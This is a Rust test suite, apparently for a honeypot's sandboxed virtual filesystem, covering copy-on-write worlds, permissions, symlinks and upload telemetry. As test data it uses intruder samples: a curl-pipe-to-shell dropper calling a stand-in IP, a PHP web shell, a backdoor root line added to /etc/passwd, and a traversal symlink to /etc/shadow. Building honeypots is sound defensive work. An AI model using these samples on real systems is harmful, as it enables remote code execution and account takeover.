//! Copy-on-write semantics, whiteouts, renames, directory deletion, shared versus private
//! worlds, symbolic links, metadata, permissions and telemetry.

mod common;

use common::*;
use rsh_vfs::*;

#[tokio::test]
async fn copy_on_write_leaves_base_and_other_actors_untouched() {
    let fx = Fx::unix(WorldMode::Private);
    let (a, b) = (actor("a"), actor("b"));
    let cwd = fx.cwd();
    let original = fx.read_str(&a, "/etc/passwd").await.unwrap();
    fx.env.advance(std::time::Duration::from_secs(60));
    let size = fx
        .vfs
        .append(
            &a,
            &cwd,
            "/etc/passwd",
            b"evil:x:0:0::/root:/bin/bash\n",
            false,
        )
        .await
        .unwrap();
    assert_eq!(size as usize, original.len() + 28);
    assert!(
        fx.read_str(&a, "/etc/passwd")
            .await
            .unwrap()
            .ends_with("evil:x:0:0::/root:/bin/bash\n")
    );
    assert_eq!(fx.read_str(&b, "/etc/passwd").await.unwrap(), original);
    // Same inode for the modified file: it is still the same file.
    let sa = fx.vfs.stat(&a, &cwd, "/etc/passwd", true).await.unwrap();
    let sb = fx.vfs.stat(&b, &cwd, "/etc/passwd", true).await.unwrap();
    assert_eq!(sa.meta.inode, sb.meta.inode);
    assert!(
        sa.meta.mtime > sb.meta.mtime,
        "modification time updated for the writer only"
    );
    let usage = fx.vfs.usage(&a).await.unwrap();
    assert_eq!(usage.files, 1);
    assert_eq!(usage.bytes, size);
    fx.vfs.check_invariants(&a).await.unwrap();
}

#[tokio::test]
async fn new_files_are_found_again_and_reported_as_uploads() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    let payload = b"#!/bin/sh\ncurl http://198.51.100.9/x | sh\n";
    fx.vfs
        .write_file(&a, &cwd, "/tmp/.x", payload)
        .await
        .unwrap();
    assert_eq!(fx.read_all(&a, "/tmp/.x").await.unwrap(), payload);
    assert_eq!(
        fx.read_all(&actor("b"), "/tmp/.x").await,
        Err(VfsError::NotFound)
    );
    let ups = uploads(&fx.obs);
    assert_eq!(ups.len(), 1);
    assert_eq!(ups[0].0, "/tmp/.x");
    assert_eq!(ups[0].1, Sha256::digest(payload));
    assert_eq!(ups[0].2, payload.len() as u64);
    assert!(ups[0].3);
    // Chunked upload: reported once, at finish.
    fx.vfs
        .write(&a, &cwd, "/tmp/big", 0, b"hello ", true)
        .await
        .unwrap();
    fx.vfs
        .write(&a, &cwd, "/tmp/big", 6, b"world", false)
        .await
        .unwrap();
    assert_eq!(uploads(&fx.obs).len(), 1);
    fx.vfs.finish_write(&a, &cwd, "/tmp/big").await.unwrap();
    let ups = uploads(&fx.obs);
    assert_eq!(ups.len(), 2);
    assert_eq!(ups[1].1, Sha256::digest(b"hello world"));
    // Finishing again without changes reports nothing.
    fx.vfs.finish_write(&a, &cwd, "/tmp/big").await.unwrap();
    assert_eq!(uploads(&fx.obs).len(), 2);
}

#[tokio::test]
async fn modified_base_file_and_deleted_dropper_are_reported() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    fx.vfs
        .append(&a, &cwd, "/home/deploy/.bash_history", b"wget x\n", false)
        .await
        .unwrap();
    // Write, then delete before finishing: the content is still reported.
    fx.vfs
        .write(&a, &cwd, "/tmp/dropper", 0, b"MZ", true)
        .await
        .unwrap();
    fx.vfs.unlink(&a, &cwd, "/tmp/dropper").await.unwrap();
    let ups = uploads(&fx.obs);
    assert_eq!(ups.len(), 1);
    assert_eq!(ups[0].0, "/tmp/dropper");
    fx.vfs.end_session(&a).await.unwrap();
    let ups = uploads(&fx.obs);
    assert_eq!(ups.len(), 2);
    assert_eq!(ups[1].0, "/home/deploy/.bash_history");
    assert!(!ups[1].3, "a modified base file is not a created file");
}

#[tokio::test]
async fn whiteouts_hide_base_entries_per_actor() {
    let fx = Fx::unix(WorldMode::Private);
    let (a, b) = (actor("a"), actor("b"));
    let cwd = fx.cwd();
    fx.vfs.unlink(&a, &cwd, "/etc/hostname").await.unwrap();
    assert_eq!(
        fx.vfs.stat(&a, &cwd, "/etc/hostname", true).await,
        Err(VfsError::NotFound)
    );
    assert!(
        !fx.names(&a, "/etc")
            .await
            .unwrap()
            .contains(&"hostname".to_owned())
    );
    assert!(
        fx.names(&b, "/etc")
            .await
            .unwrap()
            .contains(&"hostname".to_owned())
    );
    assert_eq!(
        fx.vfs.unlink(&a, &cwd, "/etc/hostname").await,
        Err(VfsError::NotFound)
    );
    // Recreate over the whiteout.
    fx.vfs
        .write_file(&a, &cwd, "/etc/hostname", b"pwned\n")
        .await
        .unwrap();
    assert_eq!(fx.read_str(&a, "/etc/hostname").await.unwrap(), "pwned\n");
    assert_eq!(fx.read_str(&b, "/etc/hostname").await.unwrap(), "web01\n");
    fx.vfs.check_invariants(&a).await.unwrap();
}

#[tokio::test]
async fn directory_deletion_and_recreation_is_opaque() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    assert_eq!(
        fx.vfs.rmdir(&a, &cwd, "/var/www/html").await,
        Err(VfsError::DirectoryNotEmpty)
    );
    assert_eq!(
        fx.vfs.rmdir(&a, &cwd, "/etc/passwd").await,
        Err(VfsError::NotADirectory)
    );
    assert_eq!(
        fx.vfs.unlink(&a, &cwd, "/etc").await,
        Err(VfsError::IsADirectory)
    );
    assert_eq!(fx.vfs.rmdir(&a, &cwd, "/").await, Err(VfsError::Busy));
    assert_eq!(
        fx.vfs.rmdir(&a, &cwd, "/home/deploy/empty/.").await,
        Err(VfsError::InvalidArgument)
    );
    fx.vfs.rmdir(&a, &cwd, "/home/deploy/empty").await.unwrap();
    fx.vfs.remove_all(&a, &cwd, "/var/www/html").await.unwrap();
    assert_eq!(
        fx.vfs
            .stat(&a, &cwd, "/var/www/html/index.html", true)
            .await,
        Err(VfsError::ParentNotFound)
    );
    fx.vfs.mkdir(&a, &cwd, "/var/www/html", None).await.unwrap();
    assert!(fx.names(&a, "/var/www/html").await.unwrap().is_empty());
    // The old content stays visible to others.
    assert_eq!(
        fx.names(&actor("b"), "/var/www/html").await.unwrap().len(),
        3
    );
    assert_eq!(
        fx.vfs.mkdir(&a, &cwd, "/var/www/html", None).await,
        Err(VfsError::AlreadyExists)
    );
    assert_eq!(
        fx.vfs.mkdir(&a, &cwd, "/nope/x", None).await,
        Err(VfsError::ParentNotFound)
    );
    assert_eq!(fx.vfs.remove_all(&a, &cwd, "/").await, Err(VfsError::Busy));
    fx.vfs.check_invariants(&a).await.unwrap();
}

#[tokio::test]
async fn rename_semantics() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    // File over existing file.
    fx.vfs
        .write_file(&a, &cwd, "/tmp/new", b"new")
        .await
        .unwrap();
    assert_eq!(
        fx.vfs
            .rename(
                &a,
                &cwd,
                "/tmp/new",
                "/etc/hostname",
                RenameOptions::default()
            )
            .await,
        Err(VfsError::AlreadyExists)
    );
    let replace = RenameOptions { replace: true };
    fx.vfs
        .rename(&a, &cwd, "/tmp/new", "/etc/hostname", replace)
        .await
        .unwrap();
    assert_eq!(fx.read_str(&a, "/etc/hostname").await.unwrap(), "new");
    assert_eq!(
        fx.vfs.stat(&a, &cwd, "/tmp/new", true).await,
        Err(VfsError::NotFound)
    );
    // Base directory renamed: content follows, old name disappears.
    fx.vfs
        .rename(&a, &cwd, "/var/www/html", "/var/www/old", replace)
        .await
        .unwrap();
    assert_eq!(
        fx.read_str(&a, "/var/www/old/index.html").await.unwrap(),
        "<html><body>It works</body></html>\n"
    );
    assert_eq!(
        fx.vfs.stat(&a, &cwd, "/var/www/html", true).await,
        Err(VfsError::NotFound)
    );
    fx.vfs
        .write_file(&a, &cwd, "/var/www/old/index.html", b"defaced")
        .await
        .unwrap();
    assert_eq!(
        fx.read_str(&a, "/var/www/old/index.html").await.unwrap(),
        "defaced"
    );
    // The symlink pointing to the old name now dangles.
    assert_eq!(
        fx.vfs
            .stat(&a, &cwd, "/var/www/current/index.html", true)
            .await,
        Err(VfsError::ParentNotFound)
    );
    // Into its own subtree.
    assert_eq!(
        fx.vfs
            .rename(&a, &cwd, "/var/www", "/var/www/old/inner", replace)
            .await,
        Err(VfsError::InvalidArgument)
    );
    // Directory over non-empty and empty directories, file over directory and back.
    fx.vfs.mkdir(&a, &cwd, "/tmp/d1", None).await.unwrap();
    fx.vfs.mkdir(&a, &cwd, "/tmp/d2", None).await.unwrap();
    fx.vfs
        .write_file(&a, &cwd, "/tmp/d2/f", b"x")
        .await
        .unwrap();
    assert_eq!(
        fx.vfs.rename(&a, &cwd, "/tmp/d1", "/tmp/d2", replace).await,
        Err(VfsError::DirectoryNotEmpty)
    );
    assert_eq!(
        fx.vfs
            .rename(&a, &cwd, "/tmp/d2/f", "/tmp/d1", replace)
            .await,
        Err(VfsError::IsADirectory)
    );
    assert_eq!(
        fx.vfs
            .rename(&a, &cwd, "/tmp/d1", "/tmp/d2/f", replace)
            .await,
        Err(VfsError::NotADirectory)
    );
    fx.vfs
        .rename(&a, &cwd, "/tmp/d2", "/tmp/d1", replace)
        .await
        .unwrap();
    assert_eq!(fx.read_str(&a, "/tmp/d1/f").await.unwrap(), "x");
    // Same path is a no-op; root cannot move.
    fx.vfs
        .rename(&a, &cwd, "/tmp/d1", "/tmp/./d1", replace)
        .await
        .unwrap();
    assert_eq!(
        fx.vfs.rename(&a, &cwd, "/", "/x", replace).await,
        Err(VfsError::Busy)
    );
    // Rename a base dir into a subdirectory of a sibling and delete inside it.
    fx.vfs
        .rename(&a, &cwd, "/home/deploy", "/tmp/d1/deploy", replace)
        .await
        .unwrap();
    fx.vfs
        .unlink(&a, &cwd, "/tmp/d1/deploy/.bash_history")
        .await
        .unwrap();
    assert_eq!(
        fx.names(&a, "/tmp/d1/deploy").await.unwrap(),
        vec!["empty".to_owned()]
    );
    // Another actor still sees the original tree.
    assert!(
        fx.read_str(&actor("b"), "/home/deploy/.bash_history")
            .await
            .is_ok()
    );
    fx.vfs.check_invariants(&a).await.unwrap();
}

#[tokio::test]
async fn shared_world_versus_private_world() {
    let shared = Fx::unix(WorldMode::Shared);
    let (a, b) = (actor("a"), actor("b"));
    let cwd = shared.cwd();
    shared
        .vfs
        .write_file(
            &a,
            &cwd,
            "/var/www/html/uploads/shell.php",
            b"<?php system($_GET['c']); ?>",
        )
        .await
        .unwrap();
    assert_eq!(
        shared
            .read_str(&b, "/var/www/html/uploads/shell.php")
            .await
            .unwrap(),
        "<?php system($_GET['c']); ?>"
    );
    assert_eq!(shared.vfs.world_key(&a), shared.vfs.world_key(&b));
    // Events name the actor that acted, in the shared world.
    let ev = shared.obs.events();
    assert!(ev.iter().any(|e| e.actor == "b" && e.world == "shared"));

    let private = Fx::unix(WorldMode::Private);
    private
        .vfs
        .write_file(&a, &cwd, "/var/www/html/uploads/shell.php", b"x")
        .await
        .unwrap();
    assert_eq!(
        private
            .read_str(&b, "/var/www/html/uploads/shell.php")
            .await,
        Err(VfsError::NotFound)
    );
    assert_ne!(private.vfs.world_key(&a), private.vfs.world_key(&b));
}

#[tokio::test]
async fn symlinks_are_followed_inside_the_tree() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    assert_eq!(
        fx.read_all(&a, "/bin/sh").await.unwrap(),
        fx.read_all(&a, "/bin/bash").await.unwrap()
    );
    let l = fx.vfs.stat(&a, &cwd, "/bin/sh", false).await.unwrap();
    assert_eq!(l.file_type, FileType::Symlink);
    assert_eq!(l.symlink_target.as_deref(), Some("bash"));
    assert_eq!(l.size, 4);
    assert_eq!(fx.vfs.read_link(&a, &cwd, "/bin/sh").await.unwrap(), "bash");
    assert_eq!(
        fx.vfs.read_link(&a, &cwd, "/bin/bash").await,
        Err(VfsError::InvalidArgument)
    );
    // Writing through a link creates the target.
    fx.vfs
        .write_file(&a, &cwd, "/var/www/current/x.php", b"x")
        .await
        .unwrap();
    assert_eq!(fx.read_str(&a, "/var/www/html/x.php").await.unwrap(), "x");
    // Attacker-made links resolve inside the root, however many `..` they carry.
    fx.vfs
        .symlink(&a, &cwd, "../../../../../../../../etc/shadow", "/tmp/s")
        .await
        .unwrap();
    assert!(
        fx.read_str(&a, "/tmp/s")
            .await
            .unwrap()
            .starts_with("root:")
    );
    assert_eq!(
        fx.vfs.symlink(&a, &cwd, "x", "/tmp/s").await,
        Err(VfsError::AlreadyExists)
    );
    assert_eq!(
        fx.vfs.symlink(&a, &cwd, "", "/tmp/e").await,
        Err(VfsError::InvalidArgument)
    );
    // Removing a link removes the link only.
    fx.vfs.unlink(&a, &cwd, "/tmp/s").await.unwrap();
    assert!(fx.read_str(&a, "/etc/shadow").await.is_ok());
    // Trailing slash forces following; on a file it is ENOTDIR.
    assert_eq!(
        fx.vfs
            .stat(&a, &cwd, "/var/www/current/", false)
            .await
            .unwrap()
            .file_type,
        FileType::Dir
    );
    assert_eq!(
        fx.vfs.stat(&a, &cwd, "/etc/passwd/", true).await,
        Err(VfsError::NotADirectory)
    );
}

#[tokio::test]
async fn metadata_and_listing() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    let s = fx.vfs.stat(&a, &cwd, "/etc/shadow", true).await.unwrap();
    assert_eq!(s.meta.mode, Mode(0o640));
    assert_eq!(s.meta.group.as_deref(), Some("shadow"));
    assert_eq!(s.meta.gid, 42);
    assert_eq!(s.meta.mtime.to_string(), "2024-02-11T08:15:00Z");
    assert_eq!(s.blocks, 8);
    let etc = fx.vfs.stat(&a, &cwd, "/etc", true).await.unwrap();
    assert_eq!(etc.size, 4096);
    assert_eq!(etc.nlink, 2);
    let var_www = fx.vfs.stat(&a, &cwd, "/var/www", true).await.unwrap();
    assert_eq!(var_www.nlink, 3);
    let blob = fx
        .vfs
        .stat(&a, &cwd, "/var/backups/wordpress.sql", true)
        .await
        .unwrap();
    assert_eq!(blob.size, BLOB.len() as u64);
    assert_eq!(
        fx.read_all(&a, "/var/backups/wordpress.sql").await.unwrap(),
        BLOB
    );
    // New entries: umask, owner from the configuration, parent mtime updated.
    fx.env.advance(std::time::Duration::from_secs(3600));
    fx.vfs
        .mkdir(&a, &cwd, "/tmp/.ICE-unix2", None)
        .await
        .unwrap();
    let d = fx
        .vfs
        .stat(&a, &cwd, "/tmp/.ICE-unix2", true)
        .await
        .unwrap();
    assert_eq!(d.meta.mode, Mode(0o755));
    let tmp = fx.vfs.stat(&a, &cwd, "/tmp", true).await.unwrap();
    assert_eq!(tmp.meta.mtime, d.meta.mtime);
    assert_eq!(tmp.nlink, 3);
    fx.vfs
        .chmod(&a, &cwd, "/tmp/.ICE-unix2", Mode(0o1777))
        .await
        .unwrap();
    assert_eq!(
        fx.vfs
            .stat(&a, &cwd, "/tmp/.ICE-unix2", true)
            .await
            .unwrap()
            .meta
            .mode,
        Mode(0o1777)
    );
    let t = Timestamp::from_unix(1_000_000_000);
    fx.vfs
        .set_times(
            &a,
            &cwd,
            "/etc/passwd",
            SetTimes {
                mtime: Some(t),
                ..Default::default()
            },
            true,
        )
        .await
        .unwrap();
    assert_eq!(
        fx.vfs
            .stat(&a, &cwd, "/etc/passwd", true)
            .await
            .unwrap()
            .meta
            .mtime,
        t
    );
    // Listing order is by key and includes links unfollowed.
    let bin = fx.vfs.list(&a, &cwd, "/bin").await.unwrap();
    assert_eq!(
        bin.iter().map(|e| e.name.as_str()).collect::<Vec<_>>(),
        vec!["bash", "sh"]
    );
    assert_eq!(bin[1].stat.file_type, FileType::Symlink);
    assert_eq!(
        fx.vfs.list(&a, &cwd, "/etc/passwd").await,
        Err(VfsError::NotADirectory)
    );
    // Relative paths and chdir.
    let www = fx.vfs.chdir(&a, &cwd, "/var/www/current").await.unwrap();
    assert_eq!(fx.vfs.display(&www), "/var/www/html");
    let idx = fx.vfs.stat(&a, &www, "index.html", true).await.unwrap();
    assert_eq!(idx.path, "/var/www/html/index.html");
    assert_eq!(
        fx.vfs.chdir(&a, &cwd, "/etc/passwd").await,
        Err(VfsError::NotADirectory)
    );
}

#[tokio::test]
async fn unix_permissions_when_credentials_are_given() {
    let fx = Fx::unix(WorldMode::Private);
    let cwd = fx.cwd();
    let www = actor("w").with_creds(creds(33, 33, "www-data"));
    assert_eq!(
        fx.read_all(&www, "/etc/shadow").await,
        Err(VfsError::PermissionDenied)
    );
    assert!(fx.read_all(&www, "/etc/passwd").await.is_ok());
    assert_eq!(
        fx.vfs.write_file(&www, &cwd, "/etc/cron.d", b"x").await,
        Err(VfsError::PermissionDenied)
    );
    fx.vfs
        .write_file(&www, &cwd, "/var/www/html/uploads/s.php", b"x")
        .await
        .unwrap();
    let s = fx
        .vfs
        .stat(&www, &cwd, "/var/www/html/uploads/s.php", true)
        .await
        .unwrap();
    assert_eq!(
        (s.meta.uid, s.meta.owner.as_deref()),
        (33, Some("www-data"))
    );
    assert_eq!(s.meta.mode, Mode(0o644));
    // Search permission on /home/deploy (0750) is denied.
    assert_eq!(
        fx.read_all(&www, "/home/deploy/.bash_history").await,
        Err(VfsError::PermissionDenied)
    );
    assert_eq!(
        fx.vfs.chmod(&www, &cwd, "/etc/passwd", Mode(0o777)).await,
        Err(VfsError::NotPermitted)
    );
    assert_eq!(
        fx.vfs
            .chown(
                &www,
                &cwd,
                "/var/www/html/uploads/s.php",
                Ownership {
                    uid: Some(0),
                    ..Default::default()
                },
                true
            )
            .await,
        Err(VfsError::NotPermitted)
    );
    // Sticky /tmp: another user cannot delete the file, its owner and root can.
    fx.vfs.write_file(&www, &cwd, "/tmp/w", b"x").await.unwrap();
    let deploy = actor("w").with_creds(creds(1000, 1000, "deploy"));
    assert_eq!(
        fx.vfs.unlink(&deploy, &cwd, "/tmp/w").await,
        Err(VfsError::NotPermitted)
    );
    let root = actor("w").with_creds(creds(0, 0, "root"));
    fx.vfs.unlink(&root, &cwd, "/tmp/w").await.unwrap();
    // Root cannot execute-search a file but can read anything.
    assert!(fx.read_all(&root, "/etc/shadow").await.is_ok());
}

#[tokio::test]
async fn read_only_filesystem_refuses_modifications() {
    let mut cfg = config("fs-ro", WorldMode::Private);
    cfg.read_only = true;
    let fx = Fx::with(UNIX, cfg);
    let a = actor("a");
    let cwd = fx.cwd();
    assert!(fx.read_all(&a, "/etc/passwd").await.is_ok());
    assert_eq!(
        fx.vfs.write_file(&a, &cwd, "/tmp/x", b"x").await,
        Err(VfsError::ReadOnlyFilesystem)
    );
    assert_eq!(
        fx.vfs.mkdir(&a, &cwd, "/tmp/x", None).await,
        Err(VfsError::ReadOnlyFilesystem)
    );
    assert_eq!(
        fx.vfs.unlink(&a, &cwd, "/etc/passwd").await,
        Err(VfsError::ReadOnlyFilesystem)
    );
    assert_eq!(
        fx.vfs.chmod(&a, &cwd, "/etc/passwd", Mode(0)).await,
        Err(VfsError::ReadOnlyFilesystem)
    );
}

#[tokio::test]
async fn reads_writes_and_truncation_at_offsets() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    let r = fx.vfs.read(&a, &cwd, "/etc/hostname", 1, 3).await.unwrap();
    assert_eq!(&r[..], b"eb0");
    assert!(
        fx.vfs
            .read(&a, &cwd, "/etc/hostname", 100, 3)
            .await
            .unwrap()
            .is_empty()
    );
    assert_eq!(
        fx.vfs.read(&a, &cwd, "/etc", 0, 3).await,
        Err(VfsError::IsADirectory)
    );
    assert_eq!(
        fx.vfs.write(&a, &cwd, "/tmp/nf", 0, b"x", false).await,
        Err(VfsError::NotFound)
    );
    // Sparse write extends with zeros.
    fx.vfs
        .write(&a, &cwd, "/tmp/sparse", 4, b"ab", true)
        .await
        .unwrap();
    assert_eq!(fx.read_all(&a, "/tmp/sparse").await.unwrap(), b"\0\0\0\0ab");
    fx.vfs
        .write(&a, &cwd, "/etc/hostname", 0, b"W", false)
        .await
        .unwrap();
    assert_eq!(fx.read_str(&a, "/etc/hostname").await.unwrap(), "Web01\n");
    fx.vfs.truncate(&a, &cwd, "/etc/hostname", 3).await.unwrap();
    assert_eq!(fx.read_str(&a, "/etc/hostname").await.unwrap(), "Web");
    fx.vfs.truncate(&a, &cwd, "/etc/hostname", 5).await.unwrap();
    assert_eq!(fx.read_all(&a, "/etc/hostname").await.unwrap(), b"Web\0\0");
    // create(): exclusive, truncate.
    assert_eq!(
        fx.vfs
            .create(
                &a,
                &cwd,
                "/etc/hostname",
                CreateOptions {
                    exclusive: true,
                    ..Default::default()
                }
            )
            .await,
        Err(VfsError::AlreadyExists)
    );
    let s = fx
        .vfs
        .create(
            &a,
            &cwd,
            "/etc/hostname",
            CreateOptions {
                truncate: true,
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(s.size, 0);
    let s = fx
        .vfs
        .create(
            &a,
            &cwd,
            "/tmp/c",
            CreateOptions {
                mode: Some(Mode(0o600)),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!((s.size, s.meta.mode), (0, Mode(0o600)));
    assert_eq!(
        fx.vfs
            .create(&a, &cwd, "/etc", CreateOptions::default())
            .await,
        Err(VfsError::IsADirectory)
    );
    assert_eq!(
        fx.vfs.write(&a, &cwd, "/tmp/newdir/", 0, b"x", true).await,
        Err(VfsError::IsADirectory)
    );
    fx.vfs.check_invariants(&a).await.unwrap();
}

#[tokio::test]
async fn every_operation_emits_a_typed_event() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    let _ = fx.vfs.stat(&a, &cwd, "/nonexistent", true).await;
    fx.vfs.mkdir(&a, &cwd, "/tmp/d", None).await.unwrap();
    let ev = fx.obs.events();
    let ops: Vec<_> = ev
        .iter()
        .filter_map(|e| match &e.kind {
            VfsEventKind::Op {
                op,
                path,
                resolved,
                result,
                ..
            } => Some((*op, path.clone(), resolved.clone(), *result)),
            _ => None,
        })
        .collect();
    assert_eq!(
        ops[0],
        (
            OpKind::Stat,
            "/nonexistent".into(),
            Some("/nonexistent".into()),
            OpResult::Error(VfsError::NotFound)
        )
    );
    assert_eq!(
        ops[1],
        (
            OpKind::Mkdir,
            "/tmp/d".into(),
            Some("/tmp/d".into()),
            OpResult::Ok
        )
    );
    let e = &ev[0];
    assert_eq!(e.actor, "a");
    assert_eq!(e.session_id.as_deref(), Some("ses-a"));
    assert_eq!(e.fs_id, "fs-unix");
    // Events serialise.
    let json = serde_json::to_string(&ev).unwrap();
    assert!(json.contains("\"event\":\"op\""));
    assert!(json.contains("\"error\":\"not_found\""));
}

/// Each upload event as (actor, session, path, size).
fn uploaders(fx: &Fx) -> Vec<(String, Option<String>, String, u64)> {
    fx.obs
        .events()
        .into_iter()
        .filter_map(|e| match e.kind {
            VfsEventKind::Upload { path, size, .. } => Some((e.actor, e.session_id, path, size)),
            _ => None,
        })
        .collect()
}

fn upload(
    actor: &str,
    session: &str,
    path: &str,
    size: u64,
) -> (String, Option<String>, String, u64) {
    (actor.into(), Some(session.into()), path.into(), size)
}

/// A write whose upload is still owed afterwards.
async fn leave_pending(fx: &Fx, actor: &Actor, path: &str, data: &[u8]) {
    fx.vfs
        .write(actor, &fx.cwd(), path, 0, data, true)
        .await
        .unwrap();
}

#[tokio::test]
async fn in_a_shared_world_an_upload_is_reported_as_its_writers() {
    let fx = Fx::unix(WorldMode::Shared);
    let a = Actor::new("a").with_session("sa");
    let b = Actor::new("b").with_session("sb");
    leave_pending(&fx, &a, "/tmp/from-a", b"aaaa").await;
    leave_pending(&fx, &b, "/tmp/from-b", b"bb").await;
    // The end of b's session reports what b wrote, and nothing of a's.
    fx.vfs.end_session(&b).await.unwrap();
    assert_eq!(uploaders(&fx), [upload("b", "sb", "/tmp/from-b", 2)]);
    fx.vfs.end_session(&a).await.unwrap();
    assert_eq!(uploaders(&fx)[1..], [upload("a", "sa", "/tmp/from-a", 4)]);
}

#[tokio::test]
async fn a_version_another_actor_overwrites_is_reported_first() {
    let fx = Fx::unix(WorldMode::Shared);
    let a = Actor::new("a").with_session("sa");
    let b = Actor::new("b").with_session("sb");
    leave_pending(&fx, &a, "/tmp/x", b"dropper").await;
    leave_pending(&fx, &b, "/tmp/x", b"no").await;
    assert_eq!(uploaders(&fx), [upload("a", "sa", "/tmp/x", 7)]);
    // Writers taking turns do not cause a report for every write.
    for _ in 0..50 {
        leave_pending(&fx, &a, "/tmp/x", b"a").await;
        leave_pending(&fx, &b, "/tmp/x", b"b").await;
    }
    assert_eq!(uploaders(&fx).len(), 2, "one early report for each");
    fx.vfs.end_session(&a).await.unwrap();
    assert_eq!(uploaders(&fx).len(), 2, "the pending change is b's");
    fx.vfs.end_session(&b).await.unwrap();
    assert_eq!(uploaders(&fx)[2..], [upload("b", "sb", "/tmp/x", 7)]);
}

#[tokio::test]
async fn touching_a_file_does_not_make_its_content_the_touchers() {
    let fx = Fx::unix(WorldMode::Shared);
    let a = Actor::new("a").with_session("sa");
    let b = Actor::new("b").with_session("sb");
    let cwd = fx.cwd();
    leave_pending(&fx, &a, "/tmp/x", b"dropper").await;
    // Bytes not written, at the end, before it and through a handle; a length already so.
    fx.vfs.append(&b, &cwd, "/tmp/x", b"", true).await.unwrap();
    fx.vfs
        .write(&b, &cwd, "/tmp/x", 3, b"", true)
        .await
        .unwrap();
    fx.vfs.truncate(&b, &cwd, "/tmp/x", 7).await.unwrap();
    let o = OpenOptions {
        read: true,
        write: true,
        ..OpenOptions::default()
    };
    let (h, _) = fx.vfs.open(&b, &cwd, "/tmp/x", o).await.unwrap();
    fx.vfs.write_at(&b, &h, Some(3), b"").await.unwrap();
    fx.vfs.close(&b, &h).await.unwrap();
    // The same on a file of the base layer.
    fx.vfs
        .append(&b, &cwd, "/etc/hostname", b"", true)
        .await
        .unwrap();
    fx.vfs.end_session(&b).await.unwrap();
    assert!(
        !uploaders(&fx).iter().any(|u| u.0 == "b"),
        "{:?}",
        uploaders(&fx)
    );
    fx.vfs.end_session(&a).await.unwrap();
    assert_eq!(uploaders(&fx), [upload("a", "sa", "/tmp/x", 7)]);
    assert_eq!(fx.read_str(&a, "/tmp/x").await.unwrap(), "dropper");
}

#[tokio::test]
async fn the_writer_of_a_pending_upload_survives_a_restart_and_eviction() {
    let fx = Fx::unix(WorldMode::Shared);
    let a = Actor::new("a").with_session("sa");
    let b = Actor::new("b").with_session("sb");
    leave_pending(&fx, &a, "/tmp/kept", b"abc").await;
    fx.vfs.persist(&a).await.unwrap();
    let node2 = fx.restart();
    node2.vfs.end_session(&b).await.unwrap();
    assert_eq!(uploaders(&node2), []);
    node2.vfs.evict(&b).await.unwrap();
    assert_eq!(uploaders(&node2), [upload("a", "sa", "/tmp/kept", 3)]);
}

/// A write of no bytes changes no content, wherever it points: it does not extend the
/// file up to its offset.
#[tokio::test]
async fn a_write_of_no_bytes_extends_nothing() {
    let fx = Fx::unix(WorldMode::Private);
    let a = actor("a");
    let cwd = fx.cwd();
    let v = &fx.vfs;
    v.write_file(&a, &cwd, "/tmp/f", b"abc").await.unwrap();
    let far = 1 << 40;
    assert_eq!(
        v.write(&a, &cwd, "/tmp/f", far, b"", false).await.unwrap(),
        3
    );
    // A new file made this way is empty.
    assert_eq!(
        v.write(&a, &cwd, "/tmp/new", far, b"", true).await.unwrap(),
        0
    );
    let o = OpenOptions {
        read: true,
        write: true,
        ..OpenOptions::default()
    };
    let (h, _) = v.open(&a, &cwd, "/tmp/f", o).await.unwrap();
    assert_eq!(v.write_at(&a, &h, Some(far), b"").await.unwrap(), 3);
    v.close(&a, &h).await.unwrap();
    assert_eq!(fx.read_all(&a, "/tmp/f").await.unwrap(), b"abc");
    assert_eq!(fx.read_all(&a, "/tmp/new").await.unwrap(), b"");
    v.check_invariants(&a).await.unwrap();
}
